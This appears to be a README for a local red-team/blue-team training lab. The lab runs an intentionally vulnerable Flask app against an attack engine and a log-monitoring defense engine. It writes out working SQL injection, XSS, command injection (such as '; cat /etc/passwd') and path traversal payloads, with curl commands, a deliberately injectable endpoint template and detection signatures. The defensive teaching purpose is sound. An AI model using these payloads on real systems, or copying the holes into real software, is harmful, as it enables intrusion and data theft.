# Real Web Application Red Team vs Blue Team System

## Overview

This system extends the Cyber Defense Arena simulation to work with **real vulnerable web applications**. Instead of simulating attacks, the agents now perform actual HTTP requests and analyze real web server logs.

## What Was Created

### 1. Vulnerable Web Application (`vulnerable_app/`)
A Flask web application with intentional security vulnerabilities for testing:

- **SQL Injection** (`/login`) - Authentication bypass via SQL injection
- **XSS** (`/search`) - Cross-site scripting vulnerabilities  
- **Command Injection** (`/ping`) - Remote code execution via command injection
- **Directory Traversal** (`/profile`) - Access arbitrary files on the system
- **Weak Authentication** - Hardcoded weak credentials

### 2. Real Attack Engine (`agents/real_attack_engine.py`)
The Red Team agent that performs actual attacks:

- **HTTP Request Testing**: Sends real POST/GET requests to endpoints
- **Vulnerability Scanning**: Tests for SQLi, XSS, Command Injection, Path Traversal
- **Payload Execution**: Uses real exploit payloads (e.g., `' OR '1'='1`)
- **Data Extraction**: Attempts to extract sensitive information from successful exploits
- **Session Management**: Maintains cookies/sessions across requests

### 3. Real Defense Engine (`agents/real_defense_engine.py`)
The Blue Team agent that monitors and defends:

- **Log Analysis**: Reads and parses actual web server log files
- **Threat Detection**: Uses regex signatures to identify attacks in logs
- **Pattern Matching**: Detects SQLi, XSS, command injection patterns
- **Defense Planning**: Generates specific mitigation strategies
- **Implementation Guides**: Provides step-by-step defense implementation steps

### 4. Demo Orchestrator (`real_web_demo.py`)
Main script that runs the complete simulation:

- **Multi-Iteration Testing**: Runs multiple attack/defense cycles
- **Real-time Monitoring**: Alternates between attack and defense phases
- **Judge Evaluation**: Scores effectiveness of both teams
- **Report Generation**: Creates comprehensive JSON reports

## Architecture

```
┌─────────────────────────────────────────────────────────────────┐
│                    Simulation Orchestrator                       │
│                         (real_web_demo.py)                       │
└────────────────────┬────────────────────────────────────────────┘
                     │
        ┌────────────┴────────────┐
        │                         │
┌───────▼────────┐       ┌────────▼─────────┐
│   Red Team     │       │    Blue Team     │
│  (Attack)      │       │   (Defense)      │
├────────────────┤       ├──────────────────┤
│ • HTTP Client  │       │ • Log Monitor    │
│ • Exploit DB   │       │ • Pattern Match  │
│ • Payload Gen  │       │ • Defense Planner│
└───────┬────────┘       └────────┬─────────┘
        │                         │
        │    ┌────────────────┐   │
        └────►│ Vulnerable App │◄──┘
             │   (Flask)      │
             ├────────────────┤
             │ • /login       │
             │ • /search      │
             │ • /ping        │
             │ • /profile     │
             └───────┬────────┘
                     │
            ┌────────▼─────────┐
            │ vulnerable_app.log│
            │ (Attack Evidence) │
            └──────────────────┘
```

## How to Use

### Prerequisites

Install the required dependencies:

```bash
pip install -r requirements.txt
```

Required packages:
- `flask>=2.3.0` - Web framework for vulnerable app
- `requests>=2.31.0` - HTTP client for Red Team
- `networkx>=3.0` - Attack graph operations
- `pydantic>=2.0` - Data validation
- `pytest>=7.0` - Testing framework

### Step 1: Start the Vulnerable Web Application

**Terminal 1:**

```bash
cd vulnerable_app
python app.py
```

You should see:
```
Starting vulnerable web application...
WARNING: This application contains intentional vulnerabilities!
DO NOT expose to the internet or production environments!
 * Running on http://0.0.0.0:5000
```

The application will be available at `http://localhost:5000`

### Step 2: Verify the App is Running

Open a browser or use curl:

```bash
curl http://localhost:5000
```

You should see the home page with links to:
- Login (`/login`)
- Search Posts (`/search`)
- Network Tool (`/ping`)
- User Profile (`/profile`)

### Step 3: Run the Red Team / Blue Team Demo

**Terminal 2:**

```bash
# From the project root
python real_web_demo.py
```

The demo will:
1. Check if the target is accessible
2. Run multiple attack/defense iterations
3. Display results in real-time
4. Generate a comprehensive report

### Step 4: View Results

After the simulation completes:
- Check console output for real-time attack/defense logs
- Review the generated `real_web_simulation_report.json` file
- Examine `vulnerable_app/vulnerable_app.log` for raw attack evidence

## What Each Agent Does

### Red Team Agent (RealAttackEngine)

#### 1. Vulnerability Assessment
Tests all endpoints for common vulnerabilities:

```python
engine = RealAttackEngine("http://localhost:5000")
results = engine.run_full_assessment()
```

**Tests performed:**
- **SQL Injection**: Tries payloads like `' OR '1'='1`, `' UNION SELECT...`, etc.
- **XSS**: Tests with `<script>alert('XSS')</script>`, `javascript:alert(1)`, etc.
- **Command Injection**: Uses `; cat /etc/passwd`, `| whoami`, etc.
- **Directory Traversal**: Attempts `../../etc/passwd`, `../../../secret.txt`, etc.

#### 2. Exploit Execution
Each test sends actual HTTP requests:

```python
# Example SQL Injection test
response = session.post(
    "http://localhost:5000/login",
    data={"username": "' OR '1'='1", "password": "anything"},
    timeout=5
)

# Check if bypass succeeded
if "dashboard" in response.text:
    print("✓ SQL Injection successful!")
```

#### 3. Data Extraction
On successful exploits, attempts to extract sensitive data:
- User credentials from database
- System files via directory traversal
- Command output from injection points

#### 4. Session Management
Maintains state across requests:
- Login to obtain session cookies
- Use authenticated sessions for protected endpoints
- Clear sessions between tests

### Blue Team Agent (RealDefenseEngine)

#### 1. Log Monitoring
Continuously monitors web server logs:

```python
engine = RealDefenseEngine("vulnerable_app/vulnerable_app.log")
threats = engine.analyze_logs()
```

**Monitored file**: `vulnerable_app/vulnerable_app.log`

#### 2. Threat Detection
Uses regex patterns to identify attacks:

**SQL Injection Signatures:**
- `union|select|insert|delete` + `from|where`
- `' OR '1'='1` patterns
- SQL comment sequences (`--`, `/*`)

**XSS Signatures:**
- `<script>...</script>` tags
- `javascript:` protocols
- Event handlers (`onerror=`, `onload=`)

**Command Injection Signatures:**
- `; command` sequences
- `| command` pipes
- System file access (`/etc/passwd`)

**Directory Traversal Signatures:**
- `../` patterns
- URL-encoded variants (`%2e%2e/`)
- Double traversal (`../../`)

#### 3. Defense Planning
Generates specific mitigation strategies:

```python
# Example defense for SQL Injection
defense_plan = [
    {
        "action": "BLOCK_IP",
        "target": ["192.168.1.100"],
        "priority": "Critical"
    },
    {
        "action": "PATCH_SQL",
        "target": ["/login"],
        "priority": "High"
    }
]
```

**Defense Actions:**
- `BLOCK_IP` - Block attacker's IP address
- `PATCH_SQL` - Implement parameterized queries
- `PATCH_XSS` - Enable output encoding
- `DISABLE_FUNCTION` - Remove dangerous functions
- `RESTRICT_ACCESS` - Limit endpoint access
- `ADD_WAF` - Deploy Web Application Firewall
- `IMPLEMENT_RATE_LIMITING` - Prevent brute force

#### 4. Implementation Guidance
Provides step-by-step instructions:

```
Applied: Implement parameterized queries
Implementation Steps:
  - Replace string concatenation with parameterized queries
  - Use prepared statements in /login endpoint
  - Example: cursor.execute('SELECT * FROM users WHERE username=?', (username,))
```

## How to Test

### Manual Testing

#### Test SQL Injection

```bash
# Using curl
curl -X POST http://localhost:5000/login \
  -d "username=' OR '1'='1" \
  -d "password=test"

# Using Python
python -c "
import requests
resp = requests.post('http://localhost:5000/login', 
  data={'username': \"' OR '1'='1\", 'password': 'test'})
print('Bypassed:' if 'dashboard' in resp.text else 'Blocked:')
print(resp.text[:200])
"
```

#### Test XSS

```bash
# Using curl
curl -X POST http://localhost:5000/search \
  -d "search=<script>alert('XSS')</script>"

# Check if payload is reflected
python -c "
import requests
resp = requests.post('http://localhost:5000/search',
  data={'search': '<script>alert(1)</script>'})
print('Vulnerable!' if '<script>' in resp.text else 'Safe')
"
```

#### Test Command Injection

```bash
# Using curl
curl -X POST http://localhost:5000/ping \
  -d "host=127.0.0.1;id"

# Check for command output
python -c "
import requests
resp = requests.post('http://localhost:5000/ping',
  data={'host': '127.0.0.1; cat /etc/passwd'})
print('Vulnerable!' if 'root:' in resp.text else 'Safe')
"
```

#### Test Directory Traversal

```bash
# Using curl
curl "http://localhost:5000/profile?file=../../etc/passwd"

# Or access the secret file
curl "http://localhost:5000/profile?file=../../secret.txt"
```

### Automated Testing

Run the full simulation:

```bash
# Full automated test
python real_web_demo.py

# Run with specific number of iterations
python -c "
from real_web_demo import RealWebSimulation
sim = RealWebSimulation('http://localhost:5000')
sim.max_iterations = 5
sim.run_full_simulation()
"
```

### Unit Testing

Test individual components:

```bash
# Test attack engine
python -c "
from agents.real_attack_engine import RealAttackEngine
engine = RealAttackEngine('http://localhost:5000')
result = engine.test_sql_injection()
print(f'SQL Injection: {result}')
"

# Test defense engine
python -c "
from agents.real_defense_engine import RealDefenseEngine
engine = RealDefenseEngine('vulnerable_app/vulnerable_app.log')
threats = engine.analyze_logs()
print(f'Detected {len(threats)} threats')
for t in threats:
    print(f'  - {t[\"type\"]} from {t[\"source\"]}')
"
```

### Integration Testing

```bash
# Run all existing tests
pytest tests/ -v

# Run specific test files
pytest tests/test_integration.py -v
```

## Expected Output

### Console Output Example

```
================================================================================
ITERATION 1/10
================================================================================

>>> RED TEAM ATTACK PHASE <<<

[Red Team] Phase 1: Scanning for vulnerabilities...
[Red Team] Testing SQL Injection...
[Red Team] Testing XSS...
[Red Team] Testing Command Injection...
[Red Team] Testing Directory Traversal...

[Red Team] Vulnerability Scan Results:
------------------------------------------------------------
  SQL Injection: ✓ VULNERABLE
    Payload: ' OR '1'='1
    Extracted Data: {'admin_password': 'admin123'}
  Cross-Site Scripting (XSS): ✓ VULNERABLE
    Payload: <script>alert('XSS')</script>
  Command Injection: ✓ VULNERABLE
    Payload: 127.0.0.1; id
    Extracted Data: uid=1000(www-data) gid=1000(www-data) groups=1000(www-data)
  Directory Traversal: ✓ VULNERABLE
    Payload: ../../etc/passwd
    Extracted Data: Access to system files confirmed
------------------------------------------------------------

>>> BLUE TEAM DEFENSE PHASE <<<

[Blue Team] Phase 1: Analyzing web server logs...
[Blue Team] Phase 2: Generating defense plan...
[Blue Team] Phase 3: Applying defenses...

[Blue Team] Threat Detection Results:
------------------------------------------------------------
  Threat: SQL_INJECTION
  Source: 127.0.0.1
  Severity: Critical
  Confidence: 85.00%
  Timestamp: 2024-01-15 10:30:45
  Pattern: ('\s*or\s*'1'\s*=\s*'1)
------------------------------------------------------------

>>> JUDGE EVALUATION PHASE <<<

[Judge] Iteration Evaluation:
------------------------------------------------------------
  Red Team Score: 10/10
  Blue Team Score: 7/10
  Detection Rate: 75.00%
  Residual Risk: High
------------------------------------------------------------
```

### Report File Example

The `real_web_simulation_report.json` contains:

```json
{
  "simulation_summary": {
    "total_iterations": 10,
    "target": "http://localhost:5000",
    "vulnerabilities_found": 4,
    "successful_attacks": 4,
    "threats_detected": 28,
    "defenses_applied": 15,
    "avg_red_team_score": 9.2,
    "avg_blue_team_score": 6.8
  },
  "attack_summary": {
    "vulnerabilities_discovered": [
      "SQL Injection",
      "Cross-Site Scripting (XSS)",
      "Command Injection",
      "Directory Traversal"
    ],
    "critical_exploits": 2,
    "high_severity_exploits": 2
  },
  "defense_summary": {
    "detection_rate": "87.5%",
    "threats_by_type": {
      "SQL_INJECTION": 10,
      "COMMAND_INJECTION": 8,
      "XSS": 5,
      "DIRECTORY_TRAVERSAL": 5
    },
    "defenses_by_action": {
      "BLOCK_IP": 8,
      "PATCH_SQL": 2,
      "PATCH_XSS": 2,
      "DISABLE_FUNCTION": 2,
      "RESTRICT_ACCESS": 1
    }
  },
  "recommendations": [
    "IMMEDIATE: Patch 2 critical vulnerabilities",
    "Improve threat detection capabilities - <80% detection rate",
    "Implement parameterized queries and input validation",
    "Enable output encoding and Content Security Policy headers",
    "Remove dangerous functions and implement command whitelisting",
    "Implement path validation and access controls",
    "Deploy Web Application Firewall (WAF)",
    "Implement rate limiting on authentication endpoints",
    "Enable comprehensive logging and monitoring",
    "Conduct regular security assessments"
  ]
}
```

## Customization

### Adding New Vulnerabilities

Edit `vulnerable_app/app.py`:

```python
@app.route('/new-endpoint', methods=['POST'])
def new_endpoint():
    user_input = request.form.get('data', '')
    # Add vulnerability here
    return render_template_string(user_input)  # XSS
```

### Adding New Attack Tests

Edit `agents/real_attack_engine.py`:

```python
def test_new_vulnerability(self) -> Dict:
    """Test for new vulnerability type"""
    payload = "malicious_payload"
    response = self.session.post(
        f"{self.base_url}/new-endpoint",
        data={"data": payload},
        timeout=5
    )
    
    vulnerable = "success_indicator" in response.text
    
    return {
        "vulnerability": "New Vulnerability",
        "location": "/new-endpoint",
        "vulnerable": vulnerable,
        "payload": payload,
        "severity": "High" if vulnerable else "None"
    }
```

### Adding New Defense Signatures

Edit `agents/real_defense_engine.py`:

```python
self.signatures = {
    # ... existing signatures ...
    "NEW_THREAT": [
        r"(new_attack_pattern)",
        r"(another_pattern)",
    ]
}
```

### Changing Target URL

Edit `real_web_demo.py` or pass as parameter:

```python
simulation = RealWebSimulation("http://your-target:8080")
```

## Troubleshooting

### "Connection refused" Error

**Problem**: Vulnerable app is not running
**Solution**: 
```bash
cd vulnerable_app
python app.py
```

### "Log file not found" Error

**Problem**: Log file path is incorrect
**Solution**: Check the path in `RealDefenseEngine` initialization:
```python
engine = RealDefenseEngine("vulnerable_app/vulnerable_app.log")
```

### No Threats Detected

**Problem**: Log monitoring hasn't picked up attacks yet
**Solution**: 
1. Run attacks manually first
2. Check that the log file exists and has content
3. Verify log format matches expected patterns

### Permission Denied

**Problem**: Cannot write to log file
**Solution**: 
```bash
chmod 666 vulnerable_app/vulnerable_app.log
```

## Security Considerations

⚠️ **IMPORTANT WARNINGS:**

1. **NEVER expose the vulnerable app to the internet**
   - Only run on localhost (127.0.0.1)
   - Use firewall rules to block external access
   - Never deploy to production

2. **Run in isolated environments**
   - Use virtual machines or containers
   - Don't run on systems with sensitive data
   - Keep it away from production networks

3. **Clean up after testing**
   ```bash
   rm -f vulnerable_app/users.db
   rm -f vulnerable_app/vulnerable_app.log
   rm -rf vulnerable_app/user_data/
   rm -f real_web_simulation_report.json
   ```

4. **Legal compliance**
   - Only test applications you own
   - Get proper authorization before testing
   - Follow responsible disclosure practices

## Summary

This system demonstrates:
- ✓ **Real HTTP-based attacks** (not simulations)
- ✓ **Actual log file monitoring** (not generated logs)
- ✓ **Working exploit payloads** (not probability calculations)
- ✓ **Specific defense recommendations** (not generic advice)
- ✓ **Measurable security metrics** (detection rates, scores)

Use this for:
- Security training and education
- Testing detection capabilities
- Developing defense strategies
- Understanding attack vectors
- Evaluating security tools

**Remember**: This is for authorized testing and education only!
